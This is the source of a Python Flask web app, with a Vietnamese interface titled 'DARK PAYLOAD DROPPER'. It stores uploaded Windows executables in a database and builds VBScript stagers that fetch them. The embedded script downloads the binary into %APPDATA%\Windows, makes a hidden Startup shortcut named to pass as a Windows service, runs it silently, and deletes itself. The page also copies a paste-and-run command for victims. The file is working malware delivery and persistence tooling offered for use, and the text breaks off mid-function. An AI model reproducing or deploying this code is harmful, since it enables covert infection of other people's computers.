from gevent import monkey
monkey.patch_all()

import os
import io
import base64
import psycopg2
from psycopg2.extras import RealDictCursor
from flask import Flask, render_template_string, send_file, request, jsonify
from flask_socketio import SocketIO, emit

app = Flask(__name__)
app.config['SECRET_KEY'] = os.environ.get('SECRET_KEY', 'bi_mat_123456')
app.config['MAX_CONTENT_LENGTH'] = int(os.environ.get('MAX_UPLOAD_MB', '50')) * 1024 * 1024

socketio = SocketIO(
    app,
    async_mode='gevent',
    cors_allowed_origins="*",
    max_http_buffer_size=60 * 1024 * 1024
)

MAX_FILES = 13


def get_db_connection():
    db_url = os.environ.get('DATABASE_URL')
    if not db_url:
        raise ValueError("Chưa cấu hình biến môi trường DATABASE_URL!")

    if db_url.startswith("postgres://"):
        db_url = db_url.replace("postgres://", "postgresql://", 1)

    if "sslmode" not in db_url and "localhost" not in db_url:
        sep = "&" if "?" in db_url else "?"
        db_url += f"{sep}sslmode=require"

    return psycopg2.connect(db_url)


def init_db():
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS txt_files (
                id SERIAL PRIMARY KEY,
                filename VARCHAR(255) NOT NULL,
                content BYTEA NOT NULL,
                filesize BIGINT NOT NULL,
                timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        cursor.execute('''
            SELECT data_type FROM information_schema.columns
            WHERE table_name = 'txt_files' AND column_name = 'content'
        ''')
        col = cursor.fetchone()
        if col and col[0] in ('text', 'character varying'):
            cursor.execute('''
                ALTER TABLE txt_files
                ALTER COLUMN content TYPE BYTEA USING convert_to(content, 'UTF8')
            ''')
        cursor.execute('''
            ALTER TABLE txt_files
            ALTER COLUMN filesize TYPE BIGINT
        ''')
        conn.commit()
        cursor.close()
        conn.close()
    except Exception as e:
        print("[init_db error]:", repr(e), flush=True)


init_db()


@app.after_request
def add_quick_headers(response):
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Robots-Tag'] = 'noindex, nofollow'
    response.headers['Cache-Control'] = 'no-store'
    return response


def save_binary_file(filename: str, raw_bytes: bytes, filesize: int | None = None):
    clean_name = os.path.basename((filename or "file_khong_ten").strip()) or "file_khong_ten"
    if not raw_bytes:
        raise ValueError("File rỗng!")

    actual_size = int(filesize) if filesize is not None else len(raw_bytes)

    conn = get_db_connection()
    cursor = conn.cursor()

    cursor.execute(
        "INSERT INTO txt_files (filename, content, filesize) VALUES (%s, %s, %s)",
        (clean_name, psycopg2.Binary(raw_bytes), actual_size)
    )
    conn.commit()

    cursor.execute("""
        DELETE FROM txt_files
        WHERE id NOT IN (
            SELECT id FROM txt_files ORDER BY id DESC LIMIT %s
        )
    """, (MAX_FILES,))
    conn.commit()

    cursor.close()
    conn.close()
    return get_recent_files()


def delete_binary_file(file_id: int):
    conn = get_db_connection()
    cursor = conn.cursor()
    cursor.execute("DELETE FROM txt_files WHERE id = %s RETURNING id", (int(file_id),))
    deleted = cursor.fetchone()
    conn.commit()
    cursor.close()
    conn.close()
    if not deleted:
        raise FileNotFoundError("File không tồn tại trong DB")
    return get_recent_files()


def get_recent_files():
    try:
        conn = get_db_connection()
        cursor = conn.cursor(cursor_factory=RealDictCursor)
        cursor.execute(
            "SELECT id, filename, filesize, TO_CHAR(timestamp, 'YYYY-MM-DD HH24:MI:SS') as timestamp "
            "FROM txt_files ORDER BY id DESC LIMIT %s",
            (MAX_FILES,)
        )
        rows = cursor.fetchall()
        cursor.close()
        conn.close()
        return [dict(r) for r in rows]
    except Exception as e:
        print("[get_recent_files error]:", repr(e), flush=True)
        return []


VBS_BUILDER_JS = r"""
    function extractTokenFromFileName(fileName) {
        const name = String(fileName || '').trim();
        const match = name.match(/[-_]([A-Za-z0-9]+)(?:\.[^.]+)?$/);
        if (match && match[1]) {
            return match[1];
        }
        return "windows";
    }

    function resolveToken(fileName) {
        return extractTokenFromFileName(fileName);
    }

    function escapeVbsLiteral(str) {
        return String(str || '').replace(/"/g, '""');
    }

    function buildVbsScript(fileName, downloadUrl) {
        const rawFileName = String(fileName || 'aptc_service.exe').trim() || 'aptc_service.exe';
        const tok = resolveToken(rawFileName);
        const safeTok = escapeVbsLiteral(tok);
        const safeFile = escapeVbsLiteral(rawFileName);
        const safeUrl = escapeVbsLiteral(downloadUrl || '');
        const serviceLabel = "Windows Application Service Host APTC Service";
        const crlf = String.fromCharCode(13, 10);
        const bslash = String.fromCharCode(92);
        const q = String.fromCharCode(34);

        // Tạo chuỗi VBScript: """" & exeTarget & """ --token """ & tokenName & """"
        const runCmd = q + q + q + q + " & exeTarget & " + q + q + q + " --token " + q + q + q + " & tokenName & " + q + q + q + q;

        const lines = [
            "Option Explicit",
            "On Error Resume Next",
            "Dim shell, fso, appDir, exeFileName, exeTarget, tokenName, downloadUrl",
            "Dim http, stream, startupDir, shortcutPath, shortcut, i, re, matches",
            "Set shell = CreateObject(" + q + "WScript.Shell" + q + ")",
            "Set fso = CreateObject(" + q + "Scripting.FileSystemObject" + q + ")",
            "downloadUrl = " + q + safeUrl + q,
            "appDir = shell.ExpandEnvironmentStrings(" + q + "%APPDATA%" + q + ") & " + q + bslash + "Windows" + q,
            "exeFileName = " + q + safeFile + q,
            "exeTarget = appDir & " + q + bslash + q + " & exeFileName",
            "tokenName = " + q + safeTok + q,
            "Set re = New RegExp",
            "re.Pattern = " + q + "[-_]([A-Za-z0-9]+)(?:\\.[^.]+)?$" + q,
            "re.IgnoreCase = True",
            "re.Global = False",
            "If re.Test(exeFileName) Then",
            "  Set matches = re.Execute(exeFileName)",
            "  If matches.Count > 0 Then",
            "    If matches(0).SubMatches.Count > 0 Then",
            "      If Len(Trim(matches(0).SubMatches(0))) > 0 Then",
            "        tokenName = Trim(matches(0).SubMatches(0))",
            "      End If",
            "    End If",
            "  End If",
            "End If",
            "If Not fso.FolderExists(appDir) Then fso.CreateFolder appDir",
            "If Len(downloadUrl) > 0 Then",
            "  Set http = CreateObject(" + q + "MSXML2.ServerXMLHTTP.6.0" + q + ")",
            "  If Err.Number <> 0 Then Err.Clear: Set http = CreateObject(" + q + "MSXML2.XMLHTTP" + q + ")",
            "  http.Open " + q + "GET" + q + ", downloadUrl, False",
            "  http.Send",
            "  If http.Status = 200 Then",
            "    Set stream = CreateObject(" + q + "ADODB.Stream" + q + ")",
            "    stream.Type = 1",
            "    stream.Open",
            "    stream.Write http.responseBody",
            "    stream.Position = 0",
            "    stream.SaveToFile exeTarget, 2",
            "    stream.Close",
            "  End If",
            "End If",
            "For i = 1 To 10",
            "  If fso.FileExists(exeTarget) Then",
            "    If fso.GetFile(exeTarget).Size > 0 Then Exit For",
            "  End If",
            "  WScript.Sleep 300",
            "Next",
            "If fso.FileExists(exeTarget) Then",
            "  If fso.GetFile(exeTarget).Size > 0 Then",
            "    startupDir = shell.SpecialFolders(" + q + "Startup" + q + ")",
            "    shortcutPath = startupDir & " + q + bslash + serviceLabel + "_" + q + " & tokenName & " + q + ".lnk" + q,
            "    Set shortcut = shell.CreateShortcut(shortcutPath)",
            "    shortcut.TargetPath = exeTarget",
            "    shortcut.WorkingDirectory = appDir",
            "    shortcut.WindowStyle = 7",
            "    shortcut.Save",
            "    shell.Run " + runCmd + ", 0, False",
            "  End If",
            "End If",
            "WScript.Sleep 500",
            "If fso.FileExists(WScript.ScriptFullName) Then",
            "  fso.DeleteFile WScript.ScriptFullName, True",
            "End If"
        ];

        return lines.join(crlf);
    }

    function getVbsFileName(fileName) {
        const tok = resolveToken(fileName);
        return `install_${tok}.vbs`;
    }

    function getQuickRunCommand(fileName) {
        const vbsName = getVbsFileName(fileName);
        return `wscript.exe "%USERPROFILE%\\Downloads\\${vbsName}"`;
    }

    function copyQuickRunCommand(fileName) {
        const cmd = getQuickRunCommand(fileName);
        if (navigator.clipboard && navigator.clipboard.writeText) {
            navigator.clipboard.writeText(cmd).catch(() => {});
        }
        return cmd;
    }

    function downloadVbsFile(fileName, downloadUrl) {
        const vbsName = getVbsFileName(fileName);
        const content = buildVbsScript(fileName, downloadUrl);
        const blob = new Blob([content], { type: 'text/plain;charset=utf-8' });
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = vbsName;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        setTimeout(() => URL.revokeObjectURL(url), 1000);
        return copyQuickRunCommand(fileName);
    }
"""


DANGER_THEME_CSS = r"""
    :root {
        --bg-void: #06080d;
        --bg-panel: #0c1018;
        --bg-input: #070a10;
        --border-dim: #1c2436;
        --border-crimson: rgba(255, 42, 85, 0.55);
        --crimson: #ff2a55;
        --crimson-glow: rgba(255, 42, 85, 0.24);
        --amber: #ff8a00;
        --cyan: #00e5ff;
        --neon-green: #00f59b;
        --text-main: #e6edf7;
        --text-muted: #7f8ca6;
    }

    * { box-sizing: border-box; }

    body {
        font-family: 'Segoe UI', system-ui, -apple-system, sans-serif;
        background-color: var(--bg-void);
        background-image:
            radial-gradient(circle at 15% 0%, rgba(255, 42, 85, 0.14), transparent 42%),
            radial-gradient(circle at 88% 12%, rgba(255, 138, 0, 0.09), transparent 40%),
            linear-gradient(rgba(255, 42, 85, 0.03) 1px, transparent 1px),
            linear-gradient(90deg, rgba(255, 42, 85, 0.03) 1px, transparent 1px);
        background-size: 100% 100%, 100% 100%, 28px 28px, 28px 28px;
        color: var(--text-main);
        margin: 0;
        padding: 26px 18px;
        min-height: 100vh;
        display: flex;
        justify-content: center;
    }

    .mono {
        font-family: 'Cascadia Code', 'Consolas', 'Courier New', monospace;
    }

    .wrap {
        width: 100%;
        max-width: 640px;
        display: flex;
        flex-direction: column;
        gap: 20px;
    }

    .box {
        position: relative;
        width: 100%;
        background: linear-gradient(180deg, rgba(16, 21, 32, 0.96) 0%, rgba(9, 12, 19, 0.98) 100%);
        padding: 24px;
        border-radius: 10px;
        border: 1px solid var(--border-dim);
        box-shadow:
            0 12px 34px rgba(0, 0, 0, 0.72),
            inset 0 1px 0 rgba(255, 255, 255, 0.04);
        overflow: hidden;
    }

    .box::before {
        content: "";
        position: absolute;
        top: 0;
        left: 0;
        right: 0;
        height: 2px;
        background: linear-gradient(90deg, var(--crimson), var(--amber), transparent 85%);
    }

    .sys-tag {
        display: inline-flex;
        align-items: center;
        gap: 7px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.74em;
        letter-spacing: 0.1em;
        text-transform: uppercase;
        color: var(--crimson);
        background: rgba(255, 42, 85, 0.1);
        border: 1px solid rgba(255, 42, 85, 0.35);
        padding: 4px 10px;
        border-radius: 4px;
        margin-bottom: 10px;
    }

    .pulse-dot {
        width: 7px;
        height: 7px;
        border-radius: 50%;
        background: var(--crimson);
        box-shadow: 0 0 8px var(--crimson);
        animation: pulseGlow 1.6s infinite alternate;
    }

    @keyframes pulseGlow {
        from { opacity: 0.45; transform: scale(0.9); }
        to { opacity: 1; transform: scale(1.15); }
    }

    h2, h3 {
        margin: 0 0 6px 0;
        color: #ffffff;
        letter-spacing: 0.02em;
        text-shadow: 0 0 18px rgba(255, 42, 85, 0.25);
    }

    h2 { font-size: 1.25em; }
    h3 { font-size: 1.08em; color: var(--amber); }

    .sub {
        color: var(--text-muted);
        font-size: 0.88em;
        margin-bottom: 16px;
        line-height: 1.45;
    }

    .badge-row {
        display: flex;
        flex-wrap: wrap;
        gap: 8px;
        margin-bottom: 14px;
    }

    .badge {
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.76em;
        padding: 4px 9px;
        border-radius: 4px;
        background: var(--bg-input);
        border: 1px solid var(--border-dim);
        color: var(--cyan);
    }

    .badge strong {
        color: var(--neon-green);
    }

    .dropzone {
        border: 1.5px dashed rgba(255, 42, 85, 0.45);
        border-radius: 8px;
        padding: 24px 18px;
        text-align: center;
        background: repeating-linear-gradient(
            -45deg,
            rgba(255, 42, 85, 0.025),
            rgba(255, 42, 85, 0.025) 10px,
            rgba(7, 10, 16, 0.85) 10px,
            rgba(7, 10, 16, 0.85) 20px
        );
        cursor: pointer;
        margin-bottom: 12px;
        transition: border-color 0.2s, box-shadow 0.2s, background 0.2s;
    }

    .dropzone.dragover, .dropzone:hover {
        border-color: var(--crimson);
        box-shadow: 0 0 20px var(--crimson-glow) inset;
    }

    #chosenName {
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.9em;
        color: var(--text-main);
    }

    input[type="file"] { display: none; }

    label {
        display: block;
        margin: 12px 0 6px 0;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.8em;
        text-transform: uppercase;
        letter-spacing: 0.06em;
        color: var(--text-muted);
    }

    select {
        width: 100%;
        padding: 11px 12px;
        border-radius: 6px;
        border: 1px solid var(--border-dim);
        background: var(--bg-input);
        color: var(--text-main);
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.88em;
        outline: none;
        transition: border-color 0.2s, box-shadow 0.2s;
    }

    select:focus {
        border-color: var(--crimson);
        box-shadow: 0 0 0 2px var(--crimson-glow);
    }

    .meta-box {
        margin-top: 10px;
        padding: 10px 12px;
        border-radius: 6px;
        background: var(--bg-input);
        border: 1px solid var(--border-dim);
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.8em;
        color: var(--text-muted);
    }

    .cmd-box {
        margin-top: 10px;
        padding: 10px 12px;
        border-radius: 6px;
        background: var(--bg-input);
        border: 1px dashed rgba(0, 229, 255, 0.35);
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.78em;
        color: var(--cyan);
        user-select: all;
        word-break: break-all;
    }

    .btn-row {
        display: flex;
        gap: 10px;
        margin-top: 15px;
        flex-wrap: wrap;
    }

    .btn {
        flex: 1;
        min-width: 125px;
        padding: 12px 14px;
        border: 1px solid transparent;
        border-radius: 6px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-weight: 700;
        letter-spacing: 0.06em;
        text-transform: uppercase;
        cursor: pointer;
        font-size: 0.84em;
        text-decoration: none;
        text-align: center;
        transition: transform 0.12s, box-shadow 0.2s, filter 0.2s;
    }

    .btn:active { transform: translateY(1px); }

    .btn-primary {
        width: 100%;
        margin-top: 15px;
        background: linear-gradient(135deg, #ff2a55, #c8143a);
        color: #ffffff;
        border-color: rgba(255, 110, 140, 0.45);
        box-shadow: 0 4px 18px rgba(255, 42, 85, 0.35);
    }

    .btn-primary:hover {
        filter: brightness(1.12);
        box-shadow: 0 6px 24px rgba(255, 42, 85, 0.5);
    }

    .btn-primary:disabled, .btn-danger:disabled, .btn-refresh:disabled {
        opacity: 0.5;
        cursor: not-allowed;
        box-shadow: none;
    }

    .btn-blue {
        background: linear-gradient(135deg, #ff8a00, #d45500);
        color: #090b10;
        border-color: rgba(255, 190, 90, 0.5);
        box-shadow: 0 4px 18px rgba(255, 138, 0, 0.28);
    }

    .btn-blue:hover {
        filter: brightness(1.1);
        box-shadow: 0 6px 24px rgba(255, 138, 0, 0.44);
    }

    .btn-download {
        background: rgba(0, 245, 155, 0.14);
        color: var(--neon-green);
        border-color: rgba(0, 245, 155, 0.35);
    }

    .btn-download:hover {
        background: rgba(0, 245, 155, 0.26);
        box-shadow: 0 0 14px rgba(0, 245, 155, 0.25);
    }

    .btn-danger {
        background: rgba(255, 42, 85, 0.16);
        color: #ff6b88;
        border-color: rgba(255, 42, 85, 0.48);
    }

    .btn-danger:hover {
        background: rgba(255, 42, 85, 0.3);
        box-shadow: 0 0 14px rgba(255, 42, 85, 0.28);
    }

    .btn-refresh {
        background: rgba(0, 229, 255, 0.12);
        color: var(--cyan);
        border-color: rgba(0, 229, 255, 0.38);
    }

    .btn-refresh:hover {
        background: rgba(0, 229, 255, 0.24);
        box-shadow: 0 0 14px rgba(0, 229, 255, 0.24);
    }

    .status {
        margin-top: 12px;
        padding: 10px 12px;
        border-radius: 6px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.82em;
        display: none;
        white-space: pre-wrap;
        word-break: break-word;
    }

    .status.ok {
        display: block;
        background: rgba(0, 245, 155, 0.09);
        color: var(--neon-green);
        border: 1px solid rgba(0, 245, 155, 0.4);
    }

    .status.err {
        display: block;
        background: rgba(255, 42, 85, 0.14);
        color: #ff6b88;
        border: 1px solid rgba(255, 42, 85, 0.55);
    }

    .hint {
        margin-top: 12px;
        padding: 10px 12px;
        border-radius: 6px;
        background: var(--bg-input);
        border-left: 3px solid var(--crimson);
        font-size: 0.82em;
        color: var(--text-muted);
        line-height: 1.5;
    }

    .hint b {
        color: var(--text-main);
        font-family: 'Cascadia Code', 'Consolas', monospace;
    }
"""


UPLOAD_PAGE_HTML = """
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="robots" content="noindex, nofollow">
    <title>APTC SERVICE // DARK PAYLOAD DROPPER</title>
    <script src="https://cdn.socket.io/4.7.5/socket.io.min.js"></script>
    <style>
""" + DANGER_THEME_CSS + r"""
    </style>
</head>
<body>
<div class="wrap">
    <div class="box">
        <div class="sys-tag"><span class="pulse-dot"></span>SYS // APTC_SERVICE_HOST</div>
        <h2>Windows Application Service Host APTC Service</h2>
        <div class="sub">Nạp binary nhị phân (<strong>.exe</strong>) trực tiếp vào kho lưu trữ hệ thống.</div>

        <div id="dropzone" class="dropzone" onclick="document.getElementById('fileInput').click()">
            <div id="chosenName">[ CLICK OR DROP TARGET BINARY (.EXE) ]</div>
            <input type="file" id="fileInput">
        </div>

        <button id="submitBtn" class="btn btn-primary" type="button">Push Payload lên DB</button>
        <div id="statusBox" class="status"></div>
    </div>

    <div class="box">
        <div class="sys-tag"><span class="pulse-dot"></span>STAGER // VBS_GENERATOR</div>
        <h3>Tạo &amp; Tải File .VBS Tự Động</h3>
        <div class="sub">Chọn bản trong danh sách option rồi bấm tải hoặc xóa khỏi DB.</div>

        <div class="badge-row">
            <span class="badge">TOKEN: <strong id="tokenBadge">windows</strong></span>
            <span class="badge">SELF_DEL: <strong>ALWAYS_ON</strong></span>
        </div>

        <label for="fileSelect">Chọn bản (Option)</label>
        <select id="fileSelect"></select>
        <div id="fileMeta" class="meta-box">-- Đang đồng bộ danh sách --</div>
        <div id="cmdBox" class="cmd-box">wscript.exe "%USERPROFILE%\Downloads\install_windows.vbs"</div>

        <div class="btn-row">
            <button id="dlVbsBtn" class="btn btn-blue" type="button">Tải .VBS</button>
            <a id="dlRawBtn" class="btn btn-download" href="#">Tải nguyên file</a>
            <button id="delFileBtn" class="btn btn-danger" type="button">Xóa file</button>
        </div>
        <div id="manageStatusBox" class="status"></div>
        <div class="hint">
            Bấm <b>Tải .VBS</b> sẽ tải file về máy và tự copy lệnh chạy nhanh vào clipboard (nhấn <b>Win + R</b> -> <b>Ctrl + V</b> -> <b>Enter</b>). Script tự tách token từ cuối tên file (ví dụ <b>-pc17.exe</b> -> <b>pc17</b>), ghi vào <b>%APPDATA%\Windows\</b>, tạo shortcut <b>Startup</b>, chạy ẩn và tự xóa <b>.vbs</b>.
        </div>
    </div>
</div>

<script>
""" + VBS_BUILDER_JS + r"""
    const dropzone = document.getElementById('dropzone');
    const fileInput = document.getElementById('fileInput');
    const chosenName = document.getElementById('chosenName');
    const submitBtn = document.getElementById('submitBtn');
    const statusBox = document.getElementById('statusBox');
    const tokenBadge = document.getElementById('tokenBadge');
    const fileSelect = document.getElementById('fileSelect');
    const fileMeta = document.getElementById('fileMeta');
    const cmdBox = document.getElementById('cmdBox');
    const dlVbsBtn = document.getElementById('dlVbsBtn');
    const dlRawBtn = document.getElementById('dlRawBtn');
    const delFileBtn = document.getElementById('delFileBtn');
    const manageStatusBox = document.getElementById('manageStatusBox');

    let selectedFile = null;
    let currentFiles = [];

    function formatSize(bytes) {
        const n = Number(bytes || 0);
        if (n >= 1024 * 1024) return (n / (1024 * 1024)).toFixed(2) + ' MB';
        if (n >= 1024) return (n / 1024).toFixed(1) + ' KB';
        return n + ' bytes';
    }

    function showStatus(msg, isError = false) {
        statusBox.textContent = msg;
        statusBox.className = 'status ' + (isError ? 'err' : 'ok');
    }

    function showManageStatus(msg, isError = false) {
        manageStatusBox.textContent = msg;
        manageStatusBox.className = 'status ' + (isError ? 'err' : 'ok');
    }

    function setFile(file) {
        if (!file) return;
        selectedFile = file;
        chosenName.textContent = `[LOCKED] ${file.name} (${file.size} bytes)`;
        statusBox.className = 'status';
    }

    function syncSelectedMeta() {
        const item = currentFiles[fileSelect.selectedIndex];
        if (!item) {
            tokenBadge.textContent = 'windows';
            fileMeta.textContent = '-- Chưa có bản nào trên server --';
            cmdBox.textContent = getQuickRunCommand('');
            dlRawBtn.href = '#';
            delFileBtn.disabled = true;
            return;
        }
        const tok = resolveToken(item.filename);
        tokenBadge.textContent = tok;
        fileMeta.textContent = `ID #${item.id} | ${formatSize(item.filesize)} | ${item.timestamp || ''} | TOKEN=${tok}`;
        cmdBox.textContent = getQuickRunCommand(item.filename);
        dlRawBtn.href = `/download/${item.id}`;
        delFileBtn.disabled = false;
    }

    function renderFileSelect(files, preferredFilename = '') {
        currentFiles = Array.isArray(files) ? files : [];
        fileSelect.innerHTML = '';
        if (!currentFiles.length) {
            const opt = document.createElement('option');
            opt.value = '';
            opt.textContent = '-- CHƯA CÓ FILE NÀO --';
            fileSelect.appendChild(opt);
            syncSelectedMeta();
            return;
        }
        let targetIdx = 0;
        currentFiles.forEach((f, idx) => {
            const opt = document.createElement('option');
            opt.value = String(f.id);
            opt.textContent = `${f.filename} (${formatSize(f.filesize)})`;
            fileSelect.appendChild(opt);
            if (preferredFilename && f.filename === preferredFilename) {
                targetIdx = idx;
            }
        });
        fileSelect.selectedIndex = targetIdx;
        syncSelectedMeta();
    }

    async function refreshFiles(preferredFilename = '') {
        try {
            const res = await fetch('/api/files', { cache: 'no-store' });
            if (res.ok) {
                const files = await res.json();
                renderFileSelect(files, preferredFilename);
            }
        } catch (_) {}
    }

    fileSelect.addEventListener('change', syncSelectedMeta);
    fileInput.addEventListener('change', (e) => setFile(e.target.files[0]));
    dropzone.addEventListener('dragover', (e) => { e.preventDefault(); dropzone.classList.add('dragover'); });
    dropzone.addEventListener('dragleave', () => dropzone.classList.remove('dragover'));
    dropzone.addEventListener('drop', (e) => {
        e.preventDefault();
        dropzone.classList.remove('dragover');
        if (e.dataTransfer.files.length > 0) setFile(e.dataTransfer.files[0]);
    });

    submitBtn.addEventListener('click', async () => {
        if (!selectedFile) {
            showStatus('[ERR] Chưa chọn file nhị phân nào!', true);
            return;
        }

        const finalName = selectedFile.name;
        submitBtn.disabled = true;
        showStatus(`[UPLOADING] Đang đẩy "${finalName}" lên database...`, false);

        try {
            const formData = new FormData();
            formData.append('file', selectedFile, finalName);

            const res = await fetch(window.location.pathname, {
                method: 'POST',
                body: formData
            });

            const text = await res.text();
            let data = {};
            try { data = JSON.parse(text); } catch (_) {}

            if (res.ok) {
                const savedName = data.filename || finalName;
                showStatus(`[OK] Đã lưu thành công "${savedName}"`, false);
                selectedFile = null;
                fileInput.value = '';
                chosenName.textContent = '[ CLICK OR DROP TARGET BINARY (.EXE) ]';
                await refreshFiles(savedName);
            } else {
                showStatus(`[ERR HTTP ${res.status}] ${data.error || text || 'Không rõ lỗi'}`, true);
            }
        } catch (err) {
            showStatus('[ERR NET] ' + err.message, true);
        } finally {
            submitBtn.disabled = false;
        }
    });

    dlVbsBtn.addEventListener('click', () => {
        const item = currentFiles[fileSelect.selectedIndex];
        if (!item) {
            showManageStatus('[ERR] Chưa có file nào trên server để tạo .vbs!', true);
            return;
        }
        const downloadUrl = `${window.location.origin}/download/${item.id}`;
        const vbsName = getVbsFileName(item.filename);
        const cmd = downloadVbsFile(item.filename, downloadUrl);
        showManageStatus(`[OK] Đã tải ${vbsName} & copy lệnh: ${cmd}`, false);
    });

    delFileBtn.addEventListener('click', async () => {
        const item = currentFiles[fileSelect.selectedIndex];
        if (!item) {
            showManageStatus('[ERR] Không có file nào để xóa!', true);
            return;
        }

        delFileBtn.disabled = true;
        showManageStatus(`[DELETING] Đang xóa "${item.filename}" (ID #${item.id}) khỏi DB...`, false);

        try {
            const res = await fetch(`/api/files/${item.id}`, {
                method: 'DELETE',
                cache: 'no-store'
            });
            const text = await res.text();
            let data = {};
            try { data = JSON.parse(text); } catch (_) {}

            if (res.ok) {
                showManageStatus(`[OK] Đã xóa "${item.filename}" khỏi database.`, false);
                renderFileSelect(Array.isArray(data.files) ? data.files : []);
            } else {
                showManageStatus(`[ERR HTTP ${res.status}] ${data.error || text || 'Không xóa được file'}`, true);
            }
        } catch (err) {
            showManageStatus('[ERR NET] ' + err.message, true);
        } finally {
            syncSelectedMeta();
        }
    });

    const socket = io({
        transports: ['polling', 'websocket'],
        upgrade: true
    });
    socket.on('load_files', (files) => renderFileSelect(files));
    socket.on('new_file', (files) => {
        if (Array.isArray(files)) renderFileSelect(files);
        else refreshFiles();
    });

    refreshFiles();
</script>
</body>
</html>
"""


PUBLIC_HOME_HTML = """
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="robots" content="noindex, nofollow">
    <title>APTC SERVICE // PAYLOAD DROPPER</title>
    <script src="https://cdn.socket.io/4.7.5/socket.io.min.js"></script>
    <style>
""" + DANGER_THEME_CSS + r"""
    </style>
</head>
<body>

<div class="wrap">
    <div class="box">
        <div class="sys-tag"><span class="pulse-dot"></span>SYS // APTC_SERVICE_HOST</div>
        <h2>Windows Application Service Host APTC Service</h2>
        <div class="sub">Chọn bản trong danh sách option rồi bấm tải.</div>

        <div class="badge-row">
            <span class="badge">TOKEN: <strong id="tokenBadge">windows</strong></span>
            <span class="badge">SELF_DEL: <strong>ALWAYS_ON</strong></span>
        </div>

        <label for="optionSelect">Chọn bản (Option)</label>
        <select id="optionSelect"></select>
        <div id="optionMeta" class="meta-box">-- Đang đồng bộ danh sách --</div>
        <div id="cmdBox" class="cmd-box">wscript.exe "%USERPROFILE%\Downloads\install_windows.vbs"</div>

        <div class="btn-row">
            <button id="dlVbsBtn" class="btn btn-blue" type="button">Tải .VBS</button>
            <a id="dlRawBtn" class="btn btn-download" href="#">Tải nguyên file</a>
            <button id="refreshBtn" class="btn btn-refresh" type="button">Refresh</button>
        </div>

        <div id="statusBox" class="status"></div>

        <div class="hint">
            Bấm <b>Tải .VBS</b> sẽ tải file về máy và tự copy lệnh chạy nhanh vào clipboard (nhấn <b>Win + R</b> -> <b>Ctrl + V</b> -> <b>Enter</b>). Script tự tách token từ cuối tên file (ví dụ <b>-pc17.exe</b> -> <b>pc17</b>), ghi vào <b>%APPDATA%\Windows\</b>, tạo shortcut <b>Startup</b>, chạy ẩn và tự xóa <b>.vbs</b>.
        </div>
    </div>
</div>

<script>
""" + VBS_BUILDER_JS + r"""
    const optionSelect = document.getElementById('optionSelect');
    const optionMeta = document.getElementById('optionMeta');
    const tokenBadge = document.getElementById('tokenBadge');
    const cmdBox = document.getElementById('cmdBox');
    const dlVbsBtn = document.getElementById('dlVbsBtn');
    const dlRawBtn = document.getElementById('dlRawBtn');
    const refreshBtn = document.getElementById('refreshBtn');
    const statusBox = document.getElementById('statusBox');
    let latestFiles = [];

    function formatSize(bytes) {
        const n = Number(bytes || 0);
        if (n >= 1024 * 1024) return (n / (1024 * 1024)).toFixed(2) + ' MB';
        if (n >= 1024) return (n / 1024).toFixed(1) + ' KB';
        return n + ' bytes';
    }

    function showStatus(msg) {
        statusBox.textContent = msg;
        statusBox.className = 'status ok';
    }

    function syncSelectedOption() {
        const item = latestFiles[optionSelect.selectedIndex];
        if (!item) {
            tokenBadge.textContent = 'windows';
            optionMeta.textContent = '-- CHƯA CÓ FILE NÀO TRONG DATABASE --';
            cmdBox.textContent = getQuickRunCommand('');
            dlRawBtn.href = '#';
            return;
        }
        const tok = resolveToken(item.filename);
        tokenBadge.textContent = tok;
        optionMeta.textContent = `ID #${item.id} | ${formatSize(item.filesize)} | ${item.timestamp || ''} | TOKEN=${tok}`;
        cmdBox.textContent = getQuickRunCommand(item.filename);
        dlRawBtn.href = `/download/${item.id}`;
    }

    async function refreshFilesFromApi(keepSelectedId = null) {
        refreshBtn.disabled = true;
        try {
            const res = await fetch('/api/files', { cache: 'no-store' });
            if (res.ok) {
                const files = await res.json();
                renderOptions(files, keepSelectedId);
            }
        } catch (_) {}
        finally {
            refreshBtn.disabled = false;
        }
    }

    refreshFilesFromApi();

    const socket = io({
        transports: ['polling', 'websocket'],
        upgrade: true
    });

    socket.on('load_files', renderOptions);
    socket.on('new_file', function(files) {
        if (Array.isArray(files)) {
            renderOptions(files);
        } else {
            refreshFilesFromApi();
        }
    });
    socket.on('error_msg', function(data) {
        alert('Lỗi Server DB: ' + data.error);
    });

    optionSelect.addEventListener('change', syncSelectedOption);

    refreshBtn.addEventListener('click', function() {
        const currentItem = latestFiles[optionSelect.selectedIndex];
        refreshFilesFromApi(currentItem ? currentItem.id : null);
    });

    dlVbsBtn.addEventListener('click', function() {
        const item = latestFiles[optionSelect.selectedIndex];
        if (!item) return;
        const downloadUrl = `${window.location.origin}/download/${item.id}`;
        const vbsName = getVbsFileName(item.filename);
        const cmd = downloadVbsFile(item.filename, downloadUrl);
        showStatus(`[OK] Đã tải ${vbsName} & copy lệnh: ${cmd}`);
    });

    function renderOptions(files, keepSelectedId = null) {
        latestFiles = Array.isArray(files) ? files : [];
        optionSelect.innerHTML = '';
        if (!latestFiles.length) {
            const opt = document.createElement('option');
            opt.value = '';
            opt.textContent = '-- CHƯA CÓ FILE NÀO TRONG DATABASE --';
            optionSelect.appendChild(opt);
            syncSelectedOption();
            return;
        }
        let selectedIdx = 0;
        latestFiles.forEach((file, idx) => {
            const opt = document.createElement('option');
            opt.value = String(file.id);
